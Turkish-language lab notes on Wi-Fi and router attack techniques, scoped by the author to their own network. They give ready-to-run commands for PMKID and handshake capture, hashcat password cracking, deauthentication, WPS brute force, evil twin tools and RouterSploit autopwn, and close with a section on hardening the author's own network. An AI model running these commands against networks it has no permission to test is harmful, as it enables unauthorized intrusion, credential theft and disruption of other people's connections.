# İLERİ SEVİYE TEKNİKLER — adaptör gelince ve ötesi (Aralık 2026)

Bu belge: hcxdumptool/PMKID akışı, router exploitation, evil twin, WPS araçları, kırma ileri teknikleri, savunma.
**Kural:** yalnızca kendi ağın (192.168.1.1 + kendi VR300) ve yazılı izinli ağlar. Deauth/evil twin = lab.

---

## 1. hcxdumptool + hcxtools — modern PMKID/EAPOL akışı
**Neden:** airodump'dan daha modern; PMKID **istemci olmadan** alınabilir (AP destekliyorsa). Kernel ≥ 6.1 ister → PC'de 6.8 ✅
**Sürüm notu:** hcxtools 8.1.1 (Aralık 2026), Debian 13'te 6.3.5. `hcxdumptool` 6.3'te bayraklar değişti: `-w <dosya>` + canlı durum (eski `--enable_status` gitti). Kurulu sürüme göre `hcxdumptool --help` bak.

**Adım 1 — hedefi sınırla (BPF ZORUNLU: aksi halde etraftaki her ağa saldırır)**
```bash
# hedef BSSID (kendi ağın)
echo "4C2EFE389780" > ~/target.txt          # iki nokta olmadan, sadece hedef BSSID
# BPF filtresi üret
sudo hcxdumptool --bpfc="wlan addr1 4C2E FE38 9780 or wlan addr2 4C2E FE38 9780 or wlan addr3 4C2E FE38 9780" > ~/target.bpf
```
**Adım 2 — yakala (kanal + filtre)**
```bash
sudo airmon-ng check kill
sudo ip link set wlan0 down && sudo iw dev wlan0 set type monitor && sudo ip link set wlan0 up
# 2.4 GHz kanal 11 (kendi kanalım) → 'a' = 2.4G, 'b' = 5G
sudo hcxdumptool -i wlan0 -c 11a --bpf=~/target.bpf -w ~/wifi-test/captures/pmkid.pcapng --rds=1
# istemcileri düşürmek istemiyorsan: --disable_disassociation ekle
```
**Adım 3 — dönüştür**
```bash
hcxpcapngtool -o ~/wifi-test/hs/pmkid.hc22000 -E ~/wifi-test/hs/essids.txt ~/wifi-test/captures/pmkid.pcapng
wc -l ~/wifi-test/hs/pmkid.hc22000            # WPA*01* = PMKID, WPA*02* = EAPOL
hcxhashtool -i ~/wifi-test/hs/pmkid.hc22000 --info=stdout     # özet/doğrulama
```
**Adım 4 — kır (mode 22000)**
```bash
# hedefe özel aday listesi üret (SSID'den: Ahmet123, turk_telekom_2026 vs.)
hcxpsktool -o /tmp/adaylar.txt -e "IRMAK1861" --networks=~/wifi-test/hs/essids.txt
RUSTICL_ENABLE=radeonsi hashcat -m 22000 -d 1 -w 3 ~/wifi-test/hs/pmkid.hc22000 /tmp/adaylar.txt
RUSTICL_ENABLE=radeonsi hashcat -m 22000 -d 1 -w 3 ~/wifi-test/hs/pmkid.hc22000 /opt/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 22000 --show ~/wifi-test/hs/pmkid.hc22000
```
**Notlar:**
- `WPA*01*` = PMKID (istemcisiz) · `WPA*02*` = EAPOL (4-yollu el sıkışma)
- PMKID her AP'de olmayabilir (roaming/802.11r bağlı) → olmazsa deauth+handshake ya da başka hedef
- **WPA3-SAE'de çalışmaz** (SAE offline kırılamaz) · PMF (802.11w) deauth'u engeller
- PCAPNG dosyalarını **birleştirme/temizleme** (özel bloklar silinir) → sadece gziple
- Capture bittikten sonra `sudo systemctl restart NetworkManager`

---

## 2. RouterSploit — router/IoT exploitation
| Sürüm | Durum | Kurulum |
|---|---|---|
| **threat9/routersploit 3.4.7** (orijinal) | PyPI'da var, 489 modül / 29 vendor; **Kali apt'ta var** | `pipx install routersploit` (Ubuntu'da apt'te yok) |
| **routersploit-2026 v3.6.0** (topluluk fork) | fingerprint motoru, **check-only** smart scan, JSON CLI, CVE tespit modülleri | zip indir → `pipx install .` (Python 3.11–3.13) |

**Kullanım (kendi modemin/VR300'de, sadece `check`):**
```
rsf > use scanners/autopwn
rsf > set target 192.168.1.1
rsf > run
rsf > use creds/routers/zyxel_default_creds   → set target 192.168.1.1 → check
rsf > search zyxel
```
**Kurallar:** önce `check` sonra `run` · `threads 1-2` (gömülü cihaz çabuk kilitlenir) · cihaz çökebilir → **ana modemde değil, VR300'de dene**
**Alternatif:** `searchsploit zyxel ex3501` / `searchsploit tp-link vr300` (exploit-db) · NSE: `nmap --script http-default-accounts,vulners 192.168.1.1`

---

## 3. Evil twin / rogue AP (lab)
| Araç | Ne | Gereksinim |
|---|---|---|
| **Airgeddon** (menü) | Evil Twin + captive portal, hazır akış | **2 arayüz** (biri sahte AP, biri deauth) |
| **Wifiphisher** | Rogue AP + phishing şablonları | 1-2 arayüz |
| **Fluxion** | Captive portal + hash yakalama | 2 arayüz |
| **Wifipumpkin3** | Python rogue AP framework | 1-2 arayüz |
**Senin durumun:** tek adaptör (MT7612U) → evil twin için **2. adaptör** gerekir (ucuz AR9271 400–450 TL yeter).
**Not:** kendi ağında lab dışında kullanma; kullanıcıya ait portal/şifre toplama = yasal suç.

---

## 4. Deauth araçları
| Araç | Örnek |
|---|---|
| `aireplay-ng` | `sudo aireplay-ng -0 5 -a <BSSID> -c <CLIENT> wlan0mon` |
| `mdk4` | `sudo mdk4 wlan0mon d -B <bssid_list>` (toplu) |
| `bettercap` | `wifi.deauth <BSSID>` (64 çerçeve, burst) |
| **Test hedefi** | VR300 (kendi router'ın) — ana modeme atma |

---

## 5. WPS araçları (kısa özet)
| Araç | Ne yapar | Not |
|---|---|---|
| `pixiewps` | Offline Pixie Dust | AP M3'e kadar gidiyorsa saniyeler; IRMAK1861 M1'de kesiyor → çalışmaz |
| `reaver` / `bully` | Online PIN brute (11.000 etkin) | Yeni modemlerde lockout; yavaş |
| `airgeddon` menüsü | Hepsini yönetir | Klonlanmış ~/airgeddon |
| `one-shot scripts` | `wpspin`, `wpscrack` (WiFiOps) | GitHub'da; python3 |
| `wash` | WPS'li ağları listeler | `sudo wash -i wlan0mon` |
**Kural:** WPS lock olduysa 60 sn bekle, aynı AP'ye ısrar etme.

---

## 6. Kırma ileri teknikleri (hashcat · RX 550 24.146 H/s)
```bash
# 1) kural ile (rockyou + best64) — ~30 dk, kapsamı 10x artırır
hashcat -m 22000 -a 0 -d 1 -w 3 hash.hc22000 /opt/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
# 2) hedefe özel aday listesi (SSID'den) → önce bu
hcxpsktool -o /tmp/aday.txt -e "IRMAK1861"
# 3) 8 haneli sayı (streaming; listeden değil)
python3 /opt/wordlists/gen-sayisal8.py | hashcat -m 22000 -a 0 -d 1 hash.hc22000
# 4) maske: 4 harf + 4 rakam
hashcat -m 22000 -a 3 -d 1 hash.hc22000 "?l?l?l?l?d?d?d?d" --increment
# 5) Türkçe liste
hashcat -m 22000 -a 0 -d 1 hash.hc22000 /opt/wordlists/turkce.txt
# 6) hashcat potfile ile birleştirme
hashcat -m 22000 hash.hc22000 --show > ~/wifi-test/rapor/cozulenler.txt
```
**Gerçekçilik:** listede/kuralda olmayan uzun rastgele şifre (14+ karakter, `A!k9#...`) → **kırılmaz**. WPA2 PBKDF2-4096 yavaş olduğu için RX 550'de 24k/s tavan.

---

## 7. Wi-Fi 6 / WPA3 / PMF — gerçek sınırlar
| Konu | Sonuç |
|---|---|
| **WPA2-PSK** | Handshake/PMKID → kırılabilir (kelime listesine bağlı) |
| **WPA2 + PMF (802.11w)** | Deauth çalışmaz → PMKID ya da istemcinin kendi reconnect'i |
| **WPA3-SAE** | **Offline kırılamaz** (SAE forward secrecy) → sahte AP/online deneme dışında yol yok |
| WPA3 transition (WPA2/WPA3 karışık) | WPA2 uyumlu istemci/AP varsa eski yol işleyebilir |
| 6 GHz (Wi-Fi 6E) | MT7612U 6 GHz desteklemez → 2 adaptör/6E kabiliyetli çip gerekir |
| WPS | Modern modellerde lockout/Pixie korumalı; IRMAK1861'de M1 kesme |

---

## 8. Savunma / sertleştirme (kendi ağın için — "mavi takım")
| Ayarlama | Neden |
|---|---|
| **WPS: kapalı** | Pixie/PIN yolu kapanır (EX3501'de kapalı tut) |
| **WPA2-PSK AES veya WPA3** | WEP/TKIP'lere geçilmez; WPA3'te SAE |
| Parola | en az 14 karakter rastgele (listede olmayan) — `openssl rand -base64 12` |
| **TR-069 (7547)** | Uzaktan yönetim açık mı → ISP gerektiriyorsa bile erişimi sınırla |
| **UPnP** | Kapat; gereksiz port açtırır |
| **Yönetici paneli şifresi** | Etiket şifresi değiştir; admin'e uzaktan erişimi kapat |
| **Misafir ağı** | IoT ayrı SSID'de; Intra-BSS izolasyonu |
| Firmware | EX3501 + VR300 güncel; eski sürüm = bilinen CVE |
| Router'da aşırı trafik uyarısı | `suricata` (PC'de) ya da router logları |
| Haftalık kontrol | `arp-scan` + `nmap -sn` → yeni/beklenmeyen cihaz |
**Saldırı vs savunma aynı araçlar:** nmap/arp-scan/router loglar = yeni cihaz tespiti.

---

## 9. Ek araç/ortam bilgileri (2026)
- **Kismet**: pasif Wi-Fi tarama + IDS (kurulu değil: `sudo apt install kismet`)
- **WiGLE**: wardriving/istatistik (web + Android)
- **Bettercap**: `wifi.assoc` ile PMKID, `wifi.deauth`, `wifi.show` (Web UI hazır)
- **hcxtools yardımcıları**: `hcxhashtool` (filtre), `hcxpsktool` (SSID adayları), `hcxeiutool` (ESSID→wordlist), `hcxmactool`
- **Wifite2**: `sudo wifite --kill --wps --pmkid` (otomatik sırayla)
- **Airgeddon**: menü → 5) WPA handshake, 6) WPS, 7) PMKID, 9) Evil Twin
- **Onlinehashcrack / wpa-sec**: dış servise hash yükleme — Stryker'da da var, güvenilir mi karar: evet/hayır (kendi hash'in, dışarıda kırılır; riskli değil ama gizlilik)

---

## 10. Yapılacaklar sırası (adaptör gelince, lab)
```
1. lsusb 0e8d:7612 → iw dev → airmon-ng → aireplay-ng --test
2. VR300'ü lab hedefi yap (kısa şifre: deneme1234) → handshake → hashcat (10 dk)  → zincir doğrulandı
3. Ana modem (IRMAK1861): önce hcxdumptool PMKID (BPF ile) → varsa kır; yoksa handshake (deauth)
4. WPS: wash ile kontrol, Pixie dene (M1'de kesiliyor)
5. Evil twin: 2. adaptör alınınca (AR9271) → VR300'deki sahte ağ (lab)
6. RouterSploit: VR300'de autopwn/check → rapor
7. Defans: WPS kapat, TR-069/UPnP kapat, şifre değiştir, firmware güncelle
```

## 11. Kaynaklar (bu turda doğrulandı)
- hcxdumptool README (ZerBea) — istisna: kernel ≥6.1, BPF zorunlu, 6.3'te bayrak değişimi
- hcxpcapngtool(1) — Debian manpage (7.1.2): `-o` → mode 22000, `--john` deprecated
- hashcat 2026 rehberi (x2q.net): mode 22000 birleşik, WPA3-SAE offline kırılamaz
- onlinehashcrack guide (2026-12-30): `--rcascan=active --rds=1`, BPF üretimi, `hcxpsktool`
- routersploit: threat9/routersploit (v3.4.7 PyPI) · routersploit-2026 (v3.6.0, check-only + MCP)
- PMKID formülü: PMKID = HMAC-SHA1-128(PMK, "PMK Name" || AP_MAC || STA_MAC)
